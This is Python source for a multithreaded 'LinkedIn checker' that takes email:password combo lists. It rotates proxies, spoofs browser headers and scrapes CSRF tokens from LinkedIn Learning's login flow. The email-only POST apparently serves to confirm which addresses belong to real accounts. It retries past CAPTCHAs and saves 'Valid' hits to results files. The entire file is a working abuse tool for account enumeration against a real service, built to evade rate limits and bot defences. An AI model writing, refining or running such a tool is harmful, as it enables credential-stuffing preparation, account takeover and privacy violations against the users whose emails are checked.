import time
import urllib.parse
import requests
import os
import threading
from queue import Queue, Empty
import sys
import random
import re
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field


@dataclass
class AtomicCounters:
    """Lock-free counters for stats - each counter has its own lock for minimal contention."""
    _bad: int = field(default=0, repr=False)
    _hit: int = field(default=0, repr=False)
    _retry: int = field(default=0, repr=False)
    _max_retry: int = field(default=0, repr=False)
    _total_checker: int = field(default=0, repr=False)
    _valid_checks: int = field(default=0, repr=False)
    _unknown: int = field(default=0, repr=False)
    _cpm: int = field(default=0, repr=False)
    _active: int = field(default=0, repr=False)  # Active threads counter
    _lock: threading.Lock = field(default_factory=threading.Lock, repr=False)

    def inc_bad(self):
        with self._lock:
            self._bad += 1
            self._valid_checks += 1

    def inc_hit(self):
        with self._lock:
            self._hit += 1
            self._valid_checks += 1

    def inc_retry(self):
        with self._lock:
            self._retry += 1
            self._total_checker += 1

    def inc_max_retry(self):
        with self._lock:
            self._max_retry += 1
            self._valid_checks += 1

    def inc_unknown(self):
        with self._lock:
            self._unknown += 1
            self._valid_checks += 1

    def inc_total_checker(self):
        with self._lock:
            self._total_checker += 1

    def start_processing(self):
        with self._lock:
            self._active += 1

    def end_processing(self):
        with self._lock:
            self._active -= 1

    def set_cpm(self, value):
        self._cpm = value

    def get_total_checker(self):
        return self._total_checker

    def snapshot(self):
        """Get a snapshot of all counters without holding lock long."""
        with self._lock:
            return {
                'bad': self._bad,
                'hit': self._hit,
                'retry': self._retry,
                'max_retry': self._max_retry,
                'valid_checks': self._valid_checks,
                'unknown': self._unknown,
                'cpm': self._cpm,
                'total_checker': self._total_checker,
                'active': self._active,
            }

# --- Configuration ---
SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
COMBO_FILE = os.path.join(SCRIPT_DIR, 'emails.txt')
PROXY_FILE = os.path.join(SCRIPT_DIR, 'proxy.txt')
DEFAULT_THREADS = 200  # 500 is too high, causes system freeze
DEFAULT_PROXY_TYPE = 'http'

# ANSI color codes
C_RESET = '\x1b[0m'
C_CYAN = '\x1b[96m'
C_YELLOW = '\x1b[93m'
C_GREEN = '\x1b[92m'
C_RED = '\x1b[91m'
C_ORANGE = '\x1b[33m'
C_MAGENTA = '\x1b[95m'
C_DARK_RED = '\x1b[31m'
C_BLUE = '\x1b[94m'

INITIAL_URL = 'https://www.linkedin.com/learning-login?appToken=QBEwGmQEm3%2BQT2sriXhSNoGfcviCFn55PeOhmd8tUHw%3D&authUUID=TKqcxoZrRfyKUW1hsDnRFw%3D%3D&redirect=lilearning%3A%2F%2Fwww.linkedin.com%2Flearning%2Fllfe-callback&source=learning-ios_2024.0229.1519'
LOGIN_URL = 'https://www.linkedin.com/learning-login/'
REQUEST_TIMEOUT = 5
MAX_RETRIES = 15
RETRY_BACKOFF_BASE = 0.5
RETRY_BACKOFF_MAX = 10.0

BASE_HEADERS = {
    'Sec-Ch-Ua': '"Chromium";v="123", "Not:A-Brand";v="8"',
    'Sec-Ch-Ua-Mobile': '?0',
    'Sec-Ch-Ua-Platform': '"Windows"',
    'Upgrade-Insecure-Requests': '1',
    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.6312.58 Safari/537.36',
    'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    'Accept-Encoding': 'gzip, deflate, br',
    'Accept-Language': 'en-US,en;q=0.9',
    'Priority': 'u=0, i',
}

print_buffer = Queue()
file_buffer = Queue()
print_lock = threading.Lock()
file_lock = threading.Lock()

# --- Functions ---

# Will be set at runtime with timestamp
RESULTS_DIR = None
LOG_FILES = {}


def init_results_folder():
    """Create timestamped results folder and set LOG_FILES paths."""
    global RESULTS_DIR, LOG_FILES
    timestamp = time.strftime('%Y-%m-%d_%H-%M-%S')
    RESULTS_DIR = os.path.join(SCRIPT_DIR, 'Results', timestamp)
    os.makedirs(RESULTS_DIR, exist_ok=True)

    LOG_FILES = {
        'hit': os.path.join(RESULTS_DIR, 'Linkedin.com Valid.txt'),
        'retry': os.path.join(RESULTS_DIR, 'Retries.txt'),
        'max_retry': os.path.join(RESULTS_DIR, 'Max_Retries.txt'),
        'format_error': os.path.join(RESULTS_DIR, 'Format_Error.txt'),
        'log': os.path.join(RESULTS_DIR, 'Debug_Log.txt'),
    }
    return RESULTS_DIR


def safe_print(*args, flush=False):
    """Safely print messages to the console."""
    message = ' '.join(map(str, args))
    print_buffer.put(message)
    if flush:
        flush_print_buffer()


def flush_print_buffer():
    """Flush the print buffer to the console, clearing the stats line first."""
    with print_lock:
        messages = []
        while True:
            try:
                messages.append(print_buffer.get_nowait())
            except Exception:
                break
        if messages:
            # Clear current stats line, print messages, leave room for stats to redraw
            sys.stdout.write('\r\x1b[2K')
            print('\n'.join(messages), flush=True)


def log_to_file(action, data):
    """Queue a timestamped log entry for file writing."""
    timestamp = time.strftime('%Y-%m-%d %H:%M:%S')
    file_buffer.put((action, f"[{timestamp}] {data}"))


def file_writer():
    """Write data from the file buffer to respective files."""
    while True:
        # Block on the first item
        first = file_buffer.get()
        batch = [first]
        file_buffer.task_done()
        # Drain up to 49 more without blocking
        for _ in range(49):
            try:
                batch.append(file_buffer.get_nowait())
                file_buffer.task_done()
            except Exception:
                break

        # Group by action to minimize file open/close
        grouped = {}
        for action, data in batch:
            grouped.setdefault(action, []).append(data)

        with file_lock:
            for action, lines in grouped.items():
                filepath = LOG_FILES.get(action)
                if not filepath:
                    continue
                try:
                    with open(filepath, 'a', encoding='utf-8') as f:
                        f.write('\n'.join(lines) + '\n')
                except Exception as e:
                    safe_print(f"Error writing to {filepath}: {e}", flush=True)


def parse_lr(source, left, right):
    """Parse a string between two other strings."""
    pattern = re.escape(left) + '(.*?)' + re.escape(right)
    match = re.search(pattern, source, re.DOTALL)
    if match:
        return match.group(1)
    return ''


class LinkedInChecker:
    """A class to check LinkedIn accounts."""

    def __init__(self):
        """Initialize the LinkedInChecker."""
        self.proxy_list = []
        self.use_proxies = False
        self.proxytype = DEFAULT_PROXY_TYPE
        # Use atomic counters for thread-safe stats without contention
        self.counters = AtomicCounters()
        self.progress = 0
        self.processed_accounts = set()
        self.processed_lock = threading.Lock()  # Only for processed_accounts set
        self.total_accounts = 0
        self.start_time = 0
        self.threads = DEFAULT_THREADS

        self.account_queue = Queue()
        self.load_combo_to_queue()  # Load directly to queue, memory efficient
        self.load_proxy()

        # Auto-adjust threads to not exceed combo count
        self.threads = min(self.threads, self.total_accounts) if self.total_accounts > 0 else 1

        self.clear()
        self.start_time = time.time()
        self.results_dir = init_results_folder()

        safe_print(f"[*] Combos: {self.total_accounts} | Proxies: {len(self.proxy_list)} | Threads: {self.threads}", flush=True)
        safe_print(f"[*] Results: {self.results_dir}", flush=True)

        threading.Thread(target=self.flush_print_buffer_periodically, daemon=True).start()
        threading.Thread(target=self.cpm_counter, daemon=True).start()
        threading.Thread(target=self.progress_counter, daemon=True).start()
        threading.Thread(target=file_writer, daemon=True).start()

    def flush_print_buffer_periodically(self):
        """Periodically flush the print buffer."""
        while True:
            flush_print_buffer()
            time.sleep(1)

    def cpm_counter(self):
        """Calculate and update checks per minute."""
        while True:
            previous = self.counters.get_total_checker()
            time.sleep(4)
            after = self.counters.get_total_checker()
            self.counters.set_cpm((after - previous) * 15)

    def progress_counter(self):
        """Calculate and update the progress."""
        while True:
            if self.total_accounts > 0:
                stats = self.counters.snapshot()
                self.progress = (stats['valid_checks'] / self.total_accounts) * 100
            else:
                self.progress = 0
            time.sleep(0.5)

    def load_combo_to_queue(self):
        """Load combos directly to queue in batches - memory efficient for large files."""
        if not os.path.isfile(COMBO_FILE):
            safe_print(f"[!] Combo file not found: {COMBO_FILE}", flush=True)
            sys.exit(1)
        try:
            count = 0
            batch_size = 10000  # Process 10k lines per batch
            batch = []

            # Use 8MB buffer for efficient reading
            with open(COMBO_FILE, 'r', encoding='utf-8', errors='ignore', buffering=8*1024*1024) as f:
                for line in f:
                    stripped = line.strip()
                    if stripped:
                        batch.append(stripped)
                        count += 1

                        # Flush batch to queue
                        if len(batch) >= batch_size:
                            for item in batch:
                                self.account_queue.put(item)
                            batch.clear()

                # Flush remaining items
                for item in batch:
                    self.account_queue.put(item)

            if count == 0:
                safe_print(f"[!] Combo file is empty: {COMBO_FILE}", flush=True)
                sys.exit(1)

            self.total_accounts = count
            safe_print(f"[+] Loaded Combos: {count} from {COMBO_FILE}", flush=True)
        except Exception as e:
            safe_print(f"[!] Error loading combos: {e}", flush=True)
            sys.exit(1)

    def load_proxy(self):
        """Auto-load proxies from PROXY_FILE if it exists."""
        if not os.path.isfile(PROXY_FILE):
            safe_print(f"[*] No proxy file found at {PROXY_FILE}, running without proxies.", flush=True)
            self.use_proxies = False
            return
        try:
            with open(PROXY_FILE, 'r', encoding='utf-8', errors='ignore') as f:
                self.proxy_list = [line.strip() for line in f if line.strip()]
            if not self.proxy_list:
                safe_print("[*] Proxy file is empty. Running without proxies.", flush=True)
                self.use_proxies = False
                return
            self.use_proxies = True
            self._detect_proxy_type()
            safe_print(f"[+] Loaded Proxies: {len(self.proxy_list)} ({self.proxytype}) from {PROXY_FILE}", flush=True)
        except Exception as e:
            safe_print(f"[!] Error loading proxies: {e}. Running without proxies.", flush=True)
            self.use_proxies = False

    def _detect_proxy_type(self):
        """Auto-detect proxy type from first proxy entry."""
        sample = self.proxy_list[0]
        if sample.startswith('socks5://'):
            self.proxytype = 'socks5'
        elif sample.startswith('socks4://'):
            self.proxytype = 'socks4'
        elif sample.startswith('http://') or sample.startswith('https://'):
            self.proxytype = 'http'
        else:
            # ip:port format — default to configured type
            self.proxytype = DEFAULT_PROXY_TYPE

    def _parse_proxy(self, raw_proxy):
        """Parse proxy string into a URL suitable for requests.
        Supports formats:
          - ip:port
          - user:pass@ip:port
          - http://ip:port
          - http://user:pass@ip:port
          - socks5://user:pass@ip:port
        Returns (proxy_url, proxy_type) or raises ValueError.
        """
        proxy = raw_proxy.strip()
        # Strip scheme prefix and detect type
        proxy_type = self.proxytype
        for scheme in ('socks5://', 'socks4://', 'https://', 'http://'):
            if proxy.lower().startswith(scheme):
                proxy_type = scheme.rstrip(':/')
                proxy = proxy[len(scheme):]
                break

        if '@' in proxy:
            # user:pass@ip:port — split from the LAST @ to handle @ in password
            at_idx = proxy.rfind('@')
            auth = proxy[:at_idx]
            host_port = proxy[at_idx + 1:]
            # Split auth into user:pass from the FIRST : only
            if ':' not in auth:
                raise ValueError(f"Missing password in proxy auth: {raw_proxy}")
            colon_idx = auth.index(':')
            proxy_user = auth[:colon_idx]
            proxy_pass = auth[colon_idx + 1:]
            ip, port = host_port.rsplit(':', 1)
            int(port)  # validate port is a number
            proxy_url = f"{proxy_type}://{proxy_user}:{proxy_pass}@{ip}:{port}"
        else:
            # ip:port
            ip, port = proxy.rsplit(':', 1)
            int(port)  # validate port is a number
            proxy_url = f"{proxy_type}://{ip}:{port}"

        return proxy_url

    def display_statistics(self):
        """Display live statistics in console and window title - independent of worker threads."""
        while True:
            elapsed_seconds = int(time.time() - self.start_time)
            mins, secs = divmod(elapsed_seconds, 60)
            hours, mins = divmod(mins, 60)

            # Get snapshot of counters - minimal lock time
            s = self.counters.snapshot()
            progress = self.progress
            total = self.total_accounts

            # Build stats with pre-defined color constants
            stats = (
                f"\r[{C_CYAN}STATS{C_RESET}] "
                f"Active: {C_CYAN}{s['active']}{C_RESET} | "
                f"Progress: {C_YELLOW}{progress:.1f}%{C_RESET} ({s['valid_checks']}/{total}) | "
                f"HIT: {C_GREEN}{s['hit']}{C_RESET} | "
                f"BAD: {C_RED}{s['bad']}{C_RESET} | "
                f"UNKNOWN: {C_ORANGE}{s['unknown']}{C_RESET} | "
                f"RETRY: {C_MAGENTA}{s['retry']}{C_RESET} | "
                f"MAX_RETRY: {C_DARK_RED}{s['max_retry']}{C_RESET} | "
                f"CPM: {C_BLUE}{s['cpm']}{C_RESET} | "
                f"Time: {hours}h{mins:02d}m{secs:02d}s  "
                f"\x1b]0;LinkedIn VM | Active: {s['active']} | {progress:.1f}% | {s['valid_checks']}/{total} | "
                f"Hits: {s['hit']} | Bad: {s['bad']} | CPM: {s['cpm']}\x07"
            )

            # Single write for both stats and title
            sys.stdout.write(stats)
            sys.stdout.flush()
            time.sleep(0.5)

    def parse_account_info(self, account_line):
        """Parse username and password from a line."""
        if ':' not in account_line:
            # No password provided, default to "1"
            return account_line.strip(), '1'
        parts = account_line.split(':', 1)
        password = parts[1].strip()
        if not password:
            password = '1'
        return parts[0].strip(), password

    def create_session(self):
        """Create a requests session with retries."""
        session = requests.Session()
        retries = Retry(total=5, backoff_factor=0.2, status_forcelist=[429, 500, 502, 503, 504])
        adapter = HTTPAdapter(max_retries=retries)
        session.mount('http://', adapter)
        session.mount('https://', adapter)
        return session

    def _handle_retry(self, account_line, reason, attempt=0):
        """Increment retry counters, log reason, and sleep with exponential backoff."""
        self.counters.inc_retry()
        log_to_file('retry', account_line)
        log_to_file('log', reason)
        delay = min(RETRY_BACKOFF_BASE * (2 ** attempt) + random.uniform(0, 0.5), RETRY_BACKOFF_MAX)
        time.sleep(delay)

    def _build_headers(self, extra=None):
        """Build request headers from BASE_HEADERS with optional overrides."""
        headers = {
            **BASE_HEADERS,
            'Sec-Fetch-Mode': 'navigate',
            'Sec-Fetch-User': '?1',
            'Sec-Fetch-Dest': 'document',
        }
        if extra:
            headers.update(extra)
        return headers

    def check_linkedin_account(self, account_line):
        """Check a single LinkedIn account."""
        username, password = self.parse_account_info(account_line)
        if not username:
            return

        self.counters.start_processing()
        try:
            self._do_check(account_line, username, password)
        finally:
            self.counters.end_processing()

    def _do_check(self, account_line, username, password):
        """Internal check logic."""
        retry_count = 0
        session = self.create_session()  # Reuse session across retries
        try:
            while retry_count < MAX_RETRIES:
                proxies_to_use = None
                try:
                    if self.use_proxies and self.proxy_list:
                        try:
                            raw_proxy = random.choice(self.proxy_list)
                            proxy_url = self._parse_proxy(raw_proxy)
                            proxies_to_use = {'http': proxy_url, 'https': proxy_url}
                        except (IndexError, ValueError):
                            self._handle_retry(account_line, f"Retry: Invalid proxy format for {username}", retry_count)
                            retry_count += 1
                            continue

                    # Step 1: GET initial page for CSRF tokens
                    headers = self._build_headers({
                        'Host': 'www.linkedin.com',
                        'Sec-Fetch-Site': 'none',
                        'Connection': 'close',
                    })
                    response = session.get(INITIAL_URL, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use)
                    response_text = response.text
                    csrf_token = parse_lr(response_text, 'name="csrfToken" value="', '"')
                    auth_uuid = parse_lr(response_text, 'name="authUUID" value="', '"')
                    app_token = parse_lr(response_text, 'name="appToken" value="', '"')

                    if '==' not in auth_uuid:
                        self.counters.inc_unknown()
                        log_to_file('log', f"BAN: Invalid authUUID for {username}")
                        return

                    # Step 2: POST login
                    content = (
                        f"csrfToken={urllib.parse.quote(csrf_token)}&email={urllib.parse.quote(username)}"
                        f"&redirect=lilearning%3A%2F%2Fwww.linkedin.com%2Flearning%2Fllfe-callback&appToken={urllib.parse.quote(app_token)}"
                        f"&authUUID={urllib.parse.quote(auth_uuid)}"
                    )
                    headers = self._build_headers({
                        'Cache-Control': 'max-age=0',
                        'Origin': 'https://www.linkedin.com',
                        'Content-Type': 'application/x-www-form-urlencoded',
                        'Sec-Fetch-Site': 'same-origin',
                        'Referer': INITIAL_URL,
                    })
                    response = session.post(
                        LOGIN_URL, data=content, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use, allow_redirects=False
                    )
                    location = response.headers.get('Location', '')

                    if 'email' not in location.lower():
                        self._handle_retry(account_line, f"Retry: Invalid Location for {username}", retry_count)
                        retry_count += 1
                        continue

                    # Step 3: Follow redirect
                    headers = self._build_headers({
                        'Cache-Control': 'max-age=0',
                        'Sec-Fetch-Site': 'same-origin',
                        'Referer': INITIAL_URL,
                    })
                    response = session.get(location, headers=headers, timeout=REQUEST_TIMEOUT, proxies=proxies_to_use)
                    response_text = response.text
                    current_url = response.url
                    self.counters.inc_total_checker()

                    if 'class="signin__inline-error-text t-14 t-bold"' in response_text:
                        self.counters.inc_bad()
                        log_to_file('log', f"KEYCHECK Failure: Invalid credentials for {username}")
                        return
                    elif any(s in current_url for s in ('fromSignIn=true', 'linkedin.com/uas/login?session_key=', 'midToken')) or 'app__change-email' in response_text:
                        self.counters.inc_hit()
                        capture = f"Linkedin.com Valid {username}:{password}"
                        with self.processed_lock:
                            if capture not in self.processed_accounts:
                                self.processed_accounts.add(capture)
                                log_to_file('hit', capture)
                        return
                    elif 'captchaInternalPath' in response_text:
                        self._handle_retry(account_line, f"KEYCHECK Retry: CAPTCHA required for {username}", retry_count)
                        retry_count += 1
                        continue
                    else:
                        self.counters.inc_bad()
                        log_to_file('log', f"KEYCHECK Bad: No matching condition for {username}")
                        return
                except requests.exceptions.Timeout:
                    self._handle_retry(account_line, f"Retry: Timeout for {username}", retry_count)
                    retry_count += 1
                except requests.exceptions.ProxyError:
                    self._handle_retry(account_line, f"Retry: Proxy error for {username}", retry_count)
                    retry_count += 1
                except requests.exceptions.RequestException as e:
                    self._handle_retry(account_line, f"Retry: Request failed for {username}: {e}", retry_count)
                    retry_count += 1

            # Max retries exceeded
            self.counters.inc_max_retry()
            log_to_file('max_retry', account_line)
        finally:
            session.close()

    def run(self):
        """Run the checker."""
        threading.Thread(target=self.display_statistics, daemon=True).start()
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            while not self.account_queue.empty():
                try:
                    account_line = self.account_queue.get_nowait()
                    futures.append(executor.submit(self.check_linkedin_account, account_line))
                    self.account_queue.task_done()
                except Empty:
                    break
                except Exception as e:
                    safe_print(f"Thread error: {e}", flush=True)

            for future in futures:
                try:
                    future.result()
                except Exception as e:
                    safe_print(f"Thread error: {e}", flush=True)

        flush_print_buffer()
        elapsed = int(time.time() - self.start_time)
        s = self.counters.snapshot()
        safe_print(
            f"\n[*] Done! Hits: {s['hit']} | Bad: {s['bad']} | Unknown: {s['unknown']} | "
            f"Retries: {s['retry']} | Max_Retries: {s['max_retry']} | Time: {elapsed}s",
            flush=True
        )

    def clear(self):
        """Clear the console."""
        os.system('cls' if os.name == 'nt' else 'clear')


if __name__ == '__main__':
    checker = LinkedInChecker()
    checker.run()